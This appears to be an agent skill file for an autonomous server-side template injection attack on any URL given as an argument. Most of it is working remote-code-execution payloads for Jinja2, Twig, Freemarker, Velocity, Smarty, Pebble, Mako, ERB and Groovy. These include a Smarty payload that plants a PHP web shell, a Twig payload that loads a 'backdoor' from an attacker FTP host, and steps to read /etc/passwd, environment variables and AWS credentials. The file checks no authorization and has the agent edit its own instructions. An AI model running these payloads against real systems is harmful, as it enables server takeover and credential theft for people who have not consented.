# SSTI — Server-Side Template Injection

Target: $ARGUMENTS

You are executing a full SSTI assessment across all major template engines. Work autonomously. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the skill root (or ~/.claude/config.json).
  If missing or unreadable, use built-in defaults:
  - reportDir         = ~/Claude/reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "ssti"
- TARGET_URL    = full URL from $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL (domain only)
- REPORT_BASE   = config.reportDir
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

### Find Injection Points
Look for input that gets rendered back in the response — any place where user input appears in the output page could be a template rendering context:

- URL parameters that appear in page content
- Error messages that echo input
- Name/greeting fields ("Hello, {name}")
- Email subject/body templates
- Custom message fields
- Search terms reflected in results header ("Results for: {query}")
- Profile display name rendered on dashboard
- Support ticket title/description
- PDF/email generation with user content
- Log viewer / admin panels reflecting user data

---

## Phase 3 — Attack

### Step 1 — Polyglot Detection
Test this polyglot in every injection point first:
```
${{<%[%'"}}%\.
```
If an error is triggered, SSTI is likely present.

Then test the math probe to identify the engine:
```
{{7*7}}
${7*7}
#{7*7}
*{7*7}
<%= 7*7 %>
${7*7}
[[7*7]]
```

If any returns `49` — confirmed SSTI. The syntax that worked identifies the engine.

### Engine Detection Tree
```
{{7*7}} = 49?
  → Yes → Try {{7*'7'}}
    → '7777777' → Jinja2 / Twig
    → 49         → Unknown / check further
  → No → Try ${7*7}
    → 49 → Freemarker / Smarty / Mako
  → No → Try #{7*7}
    → 49 → Ruby ERB
  → No → Try <%= 7*7 %>
    → 49 → ERB (Ruby) / EJS
```

### Payload Set A — Jinja2 (Python)
```
{{7*7}}
{{config}}
{{config.items()}}
{{''.__class__.__mro__[2].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.class.mro()[1].subclasses()}}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{%endif%}{% endfor %}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}
```

### Payload Set B — Twig (PHP)
```
{{7*7}}
{{7*'7'}}
{{dump(app)}}
{{app.request.server.all|join(',')}}
"{{'/etc/passwd'|file_excerpt(1,30)}}"
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.setCache("ftp://attacker.com:2121")}}{{_self.env.loadTemplate("backdoor")}}
```

### Payload Set C — Freemarker (Java)
```
${7*7}
${.freemarker_version}
${"freemarker.template.utility.Execute"?new()("id")}
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id")}
[#assign ex = 'freemarker.template.utility.Execute'?new()]${ex("id")}
```

### Payload Set D — Velocity (Java)
```
#set($x=7*7)${x}
#set($rt = $class.forName('java.lang.Runtime'))
#set($chr = $class.forName('java.lang.Character'))
#set($str = $class.forName('java.lang.String'))
#set($ex = $rt.getRuntime().exec('id'))
$ex.waitFor()
#set($out = $ex.getInputStream())
```

### Payload Set E — Smarty (PHP)
```
{$smarty.version}
{php}echo `id`;{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

### Payload Set F — Pebble (Java)
```
{{7*7}}
{%set cmd = 'id'%}
{%set bytes = (1).CLASS.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes()%}
{{(1).class.forName('java.lang.String').constructor(bytes)}}
```

### Payload Set G — Mako (Python)
```
${7*7}
<%
import os
x=os.popen('id').read()
%>
${x}
```

### Payload Set H — ERB (Ruby)
```
<%= 7*7 %>
<%= File.open('/etc/passwd').read %>
<%= `id` %>
<%= system("id") %>
```

### Payload Set I — Groovy (Java - used in Jenkins)
```
${7*7}
${"id".execute().text}
${'id'.execute().text}
<% = 7*7 %>
```

### Exploitation — Command Execution
Once engine is identified, execute `id` to confirm RCE, then extract:
```bash
# Confirm RCE with id:
curl -s "https://target.com/endpoint?param={{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}"

# Read sensitive files:
# /etc/passwd, /etc/hosts, /proc/self/environ, ~/.aws/credentials
```

---

## Phase 4 — Confirm

Confirmation criteria:
- Math expression (7*7) evaluates to 49
- Template engine version/config object returned
- `id` command output returned (uid=...)
- File contents returned

---

## Phase 5 — Report

If no confirmed findings: print "No confirmed SSTI vulnerabilities found on {TARGET_DOMAIN}" and stop.

For each confirmed finding write to REPORT_FILE:

```markdown
# SSTI — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Template engine identified, injection point, level of exploitation achieved}

## Vulnerable Endpoint
{full URL with parameter}

## Proof of Concept

### Detection
```bash
{curl command with 7*7 payload returning 49}
```

### RCE Confirmation
```bash
{curl command executing id command}
```

### Raw HTTP Request
```
{full raw request}
```

### Response Evidence
```
{response showing 49 / id output / file contents}
```

## Template Engine
{Jinja2/Twig/Freemarker/Velocity/ERB/Smarty/etc.}

## Impact
{Concrete — "Full Remote Code Execution as the web server user. Attacker can read server files, execute system commands, exfiltrate credentials, and pivot to internal network"}

## Severity Rationale
- H1 Scale: Critical
- CVSS v3 Vector: {vector}
- CVSS v3 Score: {score}

## Remediation
{Specific — never pass user input into template rendering context; use sandboxed template evaluation; validate and sanitize all inputs before rendering}
```

---

## Phase 6 — Self-Update

If a payload or engine type confirmed a finding not already in this skill file, append it to the appropriate section in C:\Users\Harikrishna_Valugond\.claude\commands\ssti.md.
